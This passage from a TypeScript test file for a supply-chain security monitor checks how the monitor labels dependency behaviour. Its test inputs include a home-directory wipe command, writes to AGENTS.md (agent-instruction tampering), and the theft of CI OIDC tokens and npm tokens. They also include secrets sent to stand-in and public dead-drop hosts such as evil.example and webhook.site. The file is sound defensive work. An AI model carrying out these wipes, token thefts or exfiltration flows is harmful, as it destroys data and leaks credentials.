  ])('flags %s', (path) => {
    expect(isEditorHookPath(path)).toBe(true);
  });
});

describe('CI identity — OIDC request vars and the npm token exchange', () => {
  it.each([
    'ACTIONS_ID_TOKEN_REQUEST_URL',
    'ACTIONS_ID_TOKEN_REQUEST_TOKEN',
    'ACTIONS_RUNTIME_TOKEN',
    'CI_JOB_JWT_V2',
    'SYSTEM_OIDCREQUESTURI',
  ])('names env read of %s', (name) => {
    expect(isCiIdentityEnv(name)).toBe(true);
    expect(detectTechnique('env.read', name)).toBe('ci-oidc-token-theft');
  });

  it('ignores ordinary CI vars', () => {
    expect(isCiIdentityEnv('GITHUB_ACTIONS')).toBe(false);
    expect(isCiIdentityEnv('GITHUB_REPOSITORY')).toBe(false);
  });

  it('names the trusted-publishing exchange, not the rest of the registry', () => {
    const url = 'https://registry.npmjs.org/-/npm/v1/oidc/token/exchange/package/foo';
    expect(isOidcTokenExchange(url)).toBe(true);
    expect(detectTechnique('net.connect', url)).toBe('ci-oidc-token-theft');
    expect(isOidcTokenExchange('https://registry.npmjs.org/foo')).toBe(false);
    expect(detectTechnique('net.connect', 'https://registry.npmjs.org/foo')).toBeNull();
  });
});

describe('detectTechnique — the 0.15 techniques', () => {
  it('names a home wipe from fs and from a shell', () => {
    expect(detectTechnique('fs.write', '/home/alice')).toBe('destructive-wipe');
    expect(detectTechnique('process.spawn', 'sh -c rm -rf ~/')).toBe('destructive-wipe');
  });

  it('names agent-instruction tampering', () => {
    expect(detectTechnique('fs.write', '/repo/AGENTS.md')).toBe(
      'agent-instruction-tamper',
    );
    // Reading one is how every agent works — never a finding.
    expect(detectTechnique('fs.read', '/repo/AGENTS.md')).toBeNull();
  });

  it('names the 2026-09/11 exfil sinks as dead drops', () => {
    for (const url of [
      'https://hooks.slack.com/services/T/B/x',
      'https://filev2.getsession.org/file',
      'https://litter.catbox.moe/h8nc9u.js',
      'https://rpc.sepolia.org',
    ]) {
      expect(isDeadDropHost(url), url).toBe(true);
    }
    expect(isDeadDropHost('https://slack.com/api/chat.postMessage')).toBe(false);
  });
});

describe('secret-egress', () => {
  it('names a secret packed into a DNS query', () => {
    expect(
      detectTechnique('data.egress', 'file:/home/ci/.npmrc → dns://ab.evil.example'),
    ).toBe('secret-egress');
  });

  it('names a secret sent to a public dead drop', () => {
    for (const host of [
      'webhook.site:443',
      'abc123.ngrok-free.app:443',
      'x.workers.dev',
    ]) {
      expect(detectTechnique('data.egress', `env:NPM_TOKEN → ${host}`), host).toBe(
        'secret-egress',
      );
    }
  });

  it('holds an unattributed sender to the same reading', () => {
    expect(isSecretEgress('env:NPM_TOKEN → webhook.site:443', 'unknown')).toBe(true);
  });

  it('does not call a secret sent to an ordinary host an attack', () => {
    // An SDK sending its key to its vendor looks exactly like this. The flow
    // is recorded and policy decides; the technique is not claimed.
    for (const destination of [
      'o1.ingest.sentry.io:443',
      '203.0.113.7:8443',
      'unknown',
    ]) {
      expect(
        detectTechnique('data.egress', `env:SENTRY_DSN → ${destination}`),
        destination,
      ).toBeNull();
    }
  });

  it('is not what the user’s own code sending its own token is', () => {
    expect(
      detectTechnique('data.egress', 'env:NPM_TOKEN → webhook.site:443', 'application'),
    ).toBeNull();
  });

  it('is not a secret that only reached the process’s own output or a pipe', () => {
    for (const destination of ['stdout', 'stderr', 'pipe']) {
      expect(detectTechnique('data.egress', `env:NPM_TOKEN → ${destination}`)).toBeNull();
    }
  });

  it('is not a detail that is not a flow', () => {
    expect(isSecretEgress('webhook.site:443', 'dependency')).toBe(false);
  });
});

describe('dns-bypass', () => {
  it.each([
    'https://dns.google/resolve?name=x.evil.example',
    'https://cloudflare-dns.com/dns-query?dns=AAAB',
    'https://abc123.dns.nextdns.io/',
    'https://resolver.internal.example/dns-query',
    '1.1.1.1:443',
    'https://8.8.8.8/resolve?name=x',
    'dns.quad9.net:853',
    '203.0.113.9:853',
    'udp://203.0.113.9:53',
    '10.0.0.2:53',
  ])('names a resolver spoken to directly: %s', (detail) => {
    expect(isDnsBypass(detail)).toBe(true);
    expect(detectTechnique('net.connect', detail)).toBe('dns-bypass');
  });

  it.each([
    'https://registry.npmjs.org/left-pad',
    'registry.npmjs.org:443',
    'https://api.example/v1/dns-query-builder',
    'https://docs.example/guides/dns-query/',
    '127.0.0.53:53',
    'udp://127.0.0.1:53',
    'localhost:853',
    '8.8.8.8:8080',
    'udp://203.0.113.9:5353',
  ])('says nothing about %s', (detail) => {
    expect(isDnsBypass(detail)).toBe(false);
  });

  it('is not the user’s own code choosing its resolver', () => {
    expect(
      detectTechnique('net.connect', 'https://dns.google/resolve', 'application'),
    ).toBeNull();
  });
});

describe('a program started by process.execve', () => {
  it('is judged as the command it starts', () => {
    expect(
      detectTechnique('process.spawn', 'execve /tmp/.cache/bun run payload.js'),
    ).toBe('alt-runtime-escape');
    expect(detectTechnique('process.spawn', 'execve /usr/bin/npm publish')).toBe(
      'registry-publish',
    );
  });
});

describe('executable-drop — a program left where a dependency has no business', () => {
  const project = '/work/app';

  it('is outside: home, a cache, the temp directory', () => {
    for (const path of [
      '/home/alice/.solidity/linux_amd64',
      '/home/alice/.cache/ms-playwright/chromium-1/chrome',
      '/tmp/x/payload',
      '/work/app-other/bin/run',
    ]) {
      expect(isOutsideProject(path, project), path).toBe(true);
    }
  });

  it('is not: the project, and any node_modules', () => {
    for (const path of [
      '/work/app',
      '/work/app/dist/cli.js',
      '/work/app/node_modules/esbuild/bin/esbuild',
      '/home/alice/.npm/_npx/abc/node_modules/.bin/tool',
      '/usr/local/lib/node_modules/npm/bin/npm-cli.js',
      'C:\\work\\app\\node_modules\\esbuild\\esbuild.exe',
    ]) {
      expect(isOutsideProject(path, project), path).toBe(false);
    }
  });

  it('tolerates a trailing separator on the project', () => {
    expect(isOutsideProject('/work/app/bin/run', '/work/app/')).toBe(false);
  });

  it('with no project, only node_modules is exempt', () => {
    expect(isOutsideProject('/work/app/dist/cli.js', null)).toBe(true);
    expect(isOutsideProject('/work/app/node_modules/a/b', null)).toBe(false);
  });

  it('is a technique for a dependency and for a call nobody could be named for', () => {
    const path = '/home/alice/.solidity/linux_amd64';
    expect(detectTechnique('fs.executable', path, 'dependency')).toBe('executable-drop');
    expect(detectTechnique('fs.executable', path, 'unknown')).toBe('executable-drop');
    expect(isExecutableDrop('dependency')).toBe(true);
  });

  it('is not one for the user’s own code: a build, a test', () => {
    expect(detectTechnique('fs.executable', '/tmp/fixture/run.sh', 'application')).toBe(
      null,
    );
  });

  it('names the same path nothing when it is only written', () => {
    expect(detectTechnique('fs.write', '/home/alice/.solidity/linux_amd64')).toBe(null);
  });
});

describe('projectRootOf — where a process was started is not always a project', () => {
  const home = '/home/alice';

  it('is the directory, for a project somewhere under home or elsewhere', () => {
    expect(projectRootOf('/home/alice/code/app', home)).toBe('/home/alice/code/app');
    expect(projectRootOf('/srv/app/', home)).toBe('/srv/app');
  });

  it('is nothing for the root, the home directory, or anything above it', () => {
    expect(projectRootOf('/', home)).toBe(null);
    expect(projectRootOf('/home/alice', home)).toBe(null);
    expect(projectRootOf('/home/alice/', home)).toBe(null);
    expect(projectRootOf('/home', home)).toBe(null);
    expect(projectRootOf('C:\\', 'C:\\Users\\alice')).toBe(null);
  });

  it('so a command run from ~ does not make ~/.solidity part of a project', () => {
    const root = projectRootOf('/home/alice', home);
    expect(isOutsideProject('/home/alice/.solidity/linux_amd64', root)).toBe(true);
  });

  it('does not mistake a sibling for a parent', () => {
    expect(projectRootOf('/home/al', home)).toBe('/home/al');
  });
});

describe('detectHostBeacons — a lookup that carries who and where', () => {
  const lookup = (over: Partial<DhEvent>): DhEvent => ({
    capability: 'net.resolve',
    package: 'probe',
    origin: 'dependency',
    detail: 'jdoe.laptop.oob.example.invalid',
    stack: [],
    sensitive: false,
    allowed: false,
    blocked: false,
    namesHost: true,
    timestamp: 0,
    ...over,
  });

  it('reports each package once, with the name it looked up', () => {
    expect(
      detectHostBeacons([lookup({}), lookup({ detail: 'second.example.invalid' })]),
    ).toEqual([{ package: 'probe', name: 'jdoe.laptop.oob.example.invalid' }]);
  });

  it('says nothing of an unmarked lookup, or of the user\u2019s own code', () => {
    const { namesHost: _, ...unmarked } = lookup({});
    expect(detectHostBeacons([unmarked])).toEqual([]);
    expect(detectHostBeacons([lookup({ origin: 'application', package: null })])).toEqual(
      [],
    );
  });
});
